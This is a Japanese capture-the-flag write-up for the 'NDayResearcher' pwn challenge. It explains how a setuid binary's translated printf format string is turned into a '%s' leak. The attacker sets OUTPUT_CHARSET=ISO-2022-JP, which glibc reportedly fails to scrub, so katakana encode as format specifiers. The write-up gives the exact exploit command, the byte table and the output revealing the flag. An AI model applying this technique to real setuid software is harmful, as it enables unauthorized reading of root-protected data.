---
title: "翻訳文で書式文字列攻撃｜BSides Algiers 2k26 NDayResearcher writeup"
slug: bsides-2k26-nday-researcher
date: 2026-12-19
kind: writeup
field: security
summary: "setuid の道具が翻訳文を printf の書式に使っている問題。glibc が消し忘れる環境変数 OUTPUT_CHARSET で翻訳文を ISO-2022-JP に変換させ、カタカナを %s に化けさせてフラグの全文を読むまでの記録。"
comment: "翻訳文を printf の書式に使うのは怖すぎる。文字コードの変換でカタカナが %s に化けるの、知ったときちょっと笑った。"
draft: true
status: "⏳ 2027/01/25 公開予定"
queue: 41
---

BSides Algiers 2k26 CTF の pwn の問題「NDayResearcher」の writeup。文字コードの変換で、翻訳文の中に `%s` が生まれてしまう。

> The patch is out. The advisory is public. The PoC isn't.
> Are you ready for your first n-day bug?

- 接続先: 大会のページで「Start Instance」を押すと `ncat --ssl-verify <ホスト> 443` が出る（チームごとのサーバー、30 分で切れる）
- 配布物: `labtoken`（x86-64 ELF）・`labtoken.c`
- タグ: format-string, setuid, pwn, glibc, n-day
- フラグ: `shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}`

## 最初に見たもの

つなぐと一般ユーザー `researcher` のシェルに入る。

```
  n-day research lab  //  box: lab-07
  A glibc advisory landed this morning (~/ADVISORY.txt).
  No public PoC yet. Prove this box is exploitable: read /root/flag.txt.
```

`labtoken` は setuid root で、`/root/flag.txt` を「先頭 8 文字だけ」見せる道具。

```c
#define _(s) gettext(s)
...
setlocale(LC_ALL, "");
bindtextdomain("labtoken", "/usr/share/locale");
textdomain("labtoken");
...
// only ever show the first 8 characters
printf(_("Lab token: %.8s******** (redacted)\n"), token);
```

```
$ ls -la /usr/local/bin/labtoken
-rwsr-xr-x 1 root root 16728 Dec 16 21:39 /usr/local/bin/labtoken
$ labtoken status
Lab token: shellmat******** (redacted)
```

## 穴

2 つが重なっている。

1. **プログラムの側**: 翻訳した文（`gettext` の戻り値）を、そのまま `printf` の書式に使っている。翻訳文の中身を変えられれば、書式を変えられる。
2. **glibc の側（CVE-2026-136270）**: `~/ADVISORY.txt` に勧告の写しが置いてある。setuid のプログラムが起動するとき、glibc は危ない環境変数を消すが、`OUTPUT_CHARSET` がその一覧に入っていなかった。`OUTPUT_CHARSET` は「翻訳文をどの文字コードに変換して返すか」を決める。対象は glibc 2.2〜2.44。

   サーバーの glibc は `2.39-0ubuntu8.9`（修正前）。

翻訳ファイルそのものは書き換えられないが、**文字コードの変換で、翻訳文のバイト列を変えられる**。

## 攻め方

### 1. 環境を調べる

```
$ locale -a
C
C.utf8
POSIX
ja_JP.UTF-8
$ ls /usr/share/locale/*/LC_MESSAGES/labtoken.mo
/usr/share/locale/de/LC_MESSAGES/labtoken.mo
/usr/share/locale/fr/LC_MESSAGES/labtoken.mo
/usr/share/locale/ja/LC_MESSAGES/labtoken.mo
```

日本語のロケールと日本語の翻訳がある。

### 2. 翻訳が効くことを確かめる

```
$ LC_ALL=ja_JP.UTF-8 LANGUAGE=ja labtoken status
トークン: shellmat********（伏せ字）
```

`C` や `C.UTF-8` のロケールでは翻訳が使われないので、`LC_ALL` に本物のロケールを入れる必要がある。

### 3. 文字コードを ISO-2022-JP に変える

ISO-2022-JP（いわゆる JIS コード）では、全角の文字は 7 ビットの 2 バイトで表される。カタカナの 1 バイト目は `0x25`、つまり ASCII の **`%`**。

| 文字 | ISO-2022-JP の 2 バイト | ASCII として読むと |
|---|---|---|
| ト | `25 48` | `%H` |
| ー | `21 3C` | `!<` |
| ク | `25 2F` | `%/` |
| ン | `25 73` | **`%s`** |

「トークン: %.8s…」を変換すると、`printf` から見た書式は `%H!<%/%s: %.8s…` になる。`%H` と `%/` は知らない指定としてそのまま出力され、**「ン」から化けた `%s` が最初の引数（トークン全体）を受け取る**。`%.8s` のような長さの制限が付いていないので、全部出る。

```
$ LC_ALL=ja_JP.UTF-8 LANGUAGE=ja OUTPUT_CHARSET=ISO-2022-JP labtoken status | od -c
0000000 033   $   B   %   H   !   <   %   /   s   h   e   l   l   m   a
0000020   t   e   s   {   0   u   t   p   u   t   _   c   h   4   r   s
0000040   3   t   _   t   u   r   n   5   _   k   4   t   4   k   4   n
0000060   4   _   1   n   t   0   _   f   0   r   m   4   t   _   s   t
0000100   r   1   n   g   5   } 033   (   B   :       (   n   u   l   l
0000120   )   *   *   *   *   *   *   *   * 033   $   B   !   J   I   z
```

- 先頭の `033 $ B` は「ここから全角」の切り替え。そのあと `%H!<%/` がそのまま出て、`%s` の場所にフラグの全文が入っている。
- 続く `%.8s` は 2 番目の引数（渡されていない）を読みにいき、`(null)` になっている。
- 切り替え用の制御文字が混ざって端末では読みにくいので、`od -c` で見た。

`%n` のような書き込みは要らず、読むだけで済む。

## TLS でシェルにコマンドを流す

接続は TLS なので、Python の `ssl` で包んだ小さなスクリプトを使った。

```python
import socket, ssl, sys
host = sys.argv[1]
ctx = ssl.create_default_context()
s = ctx.wrap_socket(socket.create_connection((host, 443), timeout=15), server_hostname=host)
# 標準入力のコマンド列を送って、出力を表示する
```

## 学び

- 翻訳文を書式に使うのは普通の書き方（`printf(_("..."), ...)`）で、ふだんは翻訳ファイルが信頼できる場所にあるから安全、という前提に乗っている。その前提を、文字コードの変換が崩した。
- ISO-2022-JP のような「7 ビットで全角を表す」文字コードは、全角の文字の中に `%` や `\` などの ASCII の記号が現れる。
- 手元で確かめたときは、翻訳文が「ラボトークン: …」だと先頭の「ラ」（`%i`）が引数を食ってしまい、うまくいかなかった。どの文字が何に化けるかは、翻訳文の中身しだい。

## 確かめていないこと

CVE 番号と対象の版は、サーバーに置かれていた `ADVISORY.txt` の写しと公開の勧告によるもの。一次情報（glibc の勧告と oss-security の投稿）とは照らしていない。
